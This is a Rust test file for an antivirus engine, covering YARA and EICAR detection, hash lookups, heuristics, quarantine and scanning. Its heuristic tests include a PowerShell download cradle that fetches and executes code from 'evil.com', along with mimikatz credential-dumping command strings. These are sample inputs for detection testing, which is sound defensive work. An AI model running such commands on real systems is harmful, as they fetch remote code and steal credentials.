use std::path::Path;

use engine::{FileInfo, ThreatLevel};
use signatures::{hash_db::{HashDatabase, HashRecord}, YaraEngine};
use heuristics::HeuristicScorer;

const EICAR: &[u8] =
    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

const FAKE_HASH: &str = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855";

fn make_file_info(tmp: &tempfile::TempDir, name: &str, data: &[u8]) -> FileInfo {
    let path = tmp.path().join(name);
    std::fs::write(&path, data).unwrap();
    FileInfo::from_path(&path).unwrap()
}

fn mem_db() -> HashDatabase {
    HashDatabase::open(Path::new(":memory:")).unwrap()
}

fn test_yara(rules_dir: &Path) -> YaraEngine {
    YaraEngine::new(rules_dir).unwrap()
}

#[test]
fn eicar_detected_by_yara() {
    let tmp  = tempfile::tempdir().unwrap();
    let yara = test_yara(tmp.path());
    let fi   = make_file_info(&tmp, "eicar.com", EICAR);
    let res  = yara.scan_bytes(EICAR, &fi, 0).unwrap();

    assert!(res.is_some(), "YARA must detect EICAR");
    let r = res.unwrap();
    assert_eq!(r.threat_name.as_deref(), Some("EICAR-Test-File"));
    assert!(r.threat_level >= ThreatLevel::Malicious);
}

#[test]
fn hash_lookup_hit() {
    let db = mem_db();
    db.insert(&HashRecord {
        sha256:       FAKE_HASH.to_string(),
        md5:          None,
        threat_name:  "Trojan.HashTest".into(),
        threat_level: ThreatLevel::Malicious,
        source:       "test".into(),
    }).unwrap();

    let rec = db.lookup_sha256(FAKE_HASH).unwrap();
    assert!(rec.is_some());
    assert_eq!(rec.unwrap().threat_name, "Trojan.HashTest");
}

#[test]
fn hash_lookup_miss() {
    let db  = mem_db();
    let rec = db.lookup_sha256("0000000000000000000000000000000000000000000000000000000000000000").unwrap();
    assert!(rec.is_none());
}

#[test]
fn hash_bulk_import_and_count() {
    let mut db = mem_db();
    let csv = "sha256,threat_name,threat_level,source\n\
               aaaa,Worm.A,malicious,feed\n\
               bbbb,Adware.B,pup,feed\n\
               cccc,Trojan.C,critical,feed\n";
    let n = db.bulk_import_csv(csv, "feed").unwrap();
    assert_eq!(n, 3);
    assert_eq!(db.count().unwrap(), 3);
}

#[test]
fn hash_lookup_case_insensitive() {
    let db = mem_db();
    db.insert(&HashRecord {
        sha256:       "ABCDEF".to_string(),
        md5:          None,
        threat_name:  "Test.Case".into(),
        threat_level: ThreatLevel::Suspicious,
        source:       "test".into(),
    }).unwrap();
    assert!(db.lookup_sha256("abcdef").unwrap().is_some());
    assert!(db.lookup_sha256("ABCDEF").unwrap().is_some());
}

#[test]
fn heuristic_detects_mimikatz_strings() {
    let tmp     = tempfile::tempdir().unwrap();
    let scorer  = HeuristicScorer::new(0.45, 0.75);
    let payload = b"sekurlsa::logonpasswords lsadump::sam privilege::debug";
    let fi      = make_file_info(&tmp, "mimi.exe", payload);
    let result  = scorer.analyze(payload, &fi, 0);
    assert!(result.is_some(), "mimikatz strings must score above suspicious threshold");
}

#[test]
fn heuristic_clean_file_no_hit() {
    let tmp    = tempfile::tempdir().unwrap();
    let scorer = HeuristicScorer::new(0.45, 0.75);
    let data   = b"Hello world this is a normal text file with nothing suspicious";
    let fi     = make_file_info(&tmp, "readme.txt", data);
    let result = scorer.analyze(data, &fi, 0);
    assert!(result.is_none(), "plain text must not trigger heuristics");
}

#[test]
fn heuristic_powershell_dropper() {
    let tmp    = tempfile::tempdir().unwrap();
    let scorer = HeuristicScorer::new(0.45, 0.75);
    let data   = b"IEX(New-Object Net.WebClient).DownloadString('http://evil.com/x') -bypass";
    let fi     = make_file_info(&tmp, "dropper.ps1", data);
    let result = scorer.analyze(data, &fi, 0);
    assert!(result.is_some(), "PowerShell download cradle must be detected");
}

#[test]
fn quarantine_encrypt_and_restore() {
    let tmp       = tempfile::tempdir().unwrap();
    let vault_dir = tmp.path().join("vault");
    let src_dir   = tmp.path().join("files");
    std::fs::create_dir_all(&src_dir).unwrap();

    let payload = b"MZfake executable content 12345";
    let src     = src_dir.join("malware.exe");
    std::fs::write(&src, payload).unwrap();

    let vault = quarantine::QuarantineVault::open(&vault_dir).unwrap();
    let entry = vault.quarantine(&src, "aabbcc", "Trojan.Test", "malicious").unwrap();

    assert!(!src.exists(), "original must be deleted after quarantine");
    assert_eq!(vault.count().unwrap(), 1);

    let restored = tmp.path().join("restored.exe");
    vault.restore(&entry.id, Some(&restored)).unwrap();

    assert!(restored.exists(), "restored file must exist");
    assert_eq!(std::fs::read(&restored).unwrap(), payload, "restored content must match original");
    assert_eq!(vault.count().unwrap(), 0);
}

#[test]
fn quarantine_delete_permanently() {
    let tmp       = tempfile::tempdir().unwrap();
    let vault_dir = tmp.path().join("vault");
    let src_dir   = tmp.path().join("files");
    std::fs::create_dir_all(&src_dir).unwrap();

    let src = src_dir.join("bad.dll");
    std::fs::write(&src, b"MZbaddll").unwrap();

    let vault = quarantine::QuarantineVault::open(&vault_dir).unwrap();
    let entry = vault.quarantine(&src, "deadbeef", "Backdoor.Test", "critical").unwrap();
    assert_eq!(vault.count().unwrap(), 1);

    vault.delete_permanently(&entry.id).unwrap();
    assert_eq!(vault.count().unwrap(), 0);
}

#[test]
fn entropy_zero_for_uniform_data() {
    let data = vec![0u8; 512];
    let e = engine::hash::shannon_entropy(&data);
    assert_eq!(e, 0.0);
}

#[test]
fn entropy_max_for_random_data() {
    let data: Vec<u8> = (0..=255u8).cycle().take(2048).collect();
    let e = engine::hash::shannon_entropy(&data);
    assert!((e - 8.0).abs() < 0.05, "entropy was {}", e);
}

#[test]
fn hash_file_known_value() {
    let tmp  = tempfile::tempdir().unwrap();
    let path = tmp.path().join("test.bin");
    std::fs::write(&path, b"hello").unwrap();
    let (sha, md5) = engine::hash::hash_file(&path).unwrap();
    assert_eq!(sha, "2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824");
    assert_eq!(md5,  "5d41402abc4b2a76b9719d911017c592");
}

#[test]
fn scan_job_quick_scan_runs() {
    use scanner::FileScanner;
    use engine::ScanJob;

    let tmp     = tempfile::tempdir().unwrap();
    let rules   = tmp.path().join("rules");
    std::fs::create_dir_all(&rules).unwrap();

    let mut config        = engine::config::EngineConfig::default();
    config.db_path        = tmp.path().join("test.db");
    config.definitions_dir = rules.clone();
    config.quick_scan_paths = vec![tmp.path().to_path_buf()];

    std::fs::write(tmp.path().join("readme.txt"), b"just a text file").unwrap();
    std::fs::write(tmp.path().join("another.txt"), b"another text file").unwrap();

    let hash_db = signatures::HashDatabase::open(&config.db_path).unwrap();
    let yara    = signatures::YaraEngine::new(&rules).unwrap();
    let scanner = FileScanner::new(config, hash_db, yara);
    let job     = ScanJob::new(engine::ScanKind::QuickScan);

    let (rx, _) = scanner.start(job);
    let mut finished = false;
    for event in rx {
        if matches!(event, engine::events::EngineEvent::ScanFinished(_)) {
            finished = true;
            break;
        }
    }
    assert!(finished, "scan must emit ScanFinished event");
}
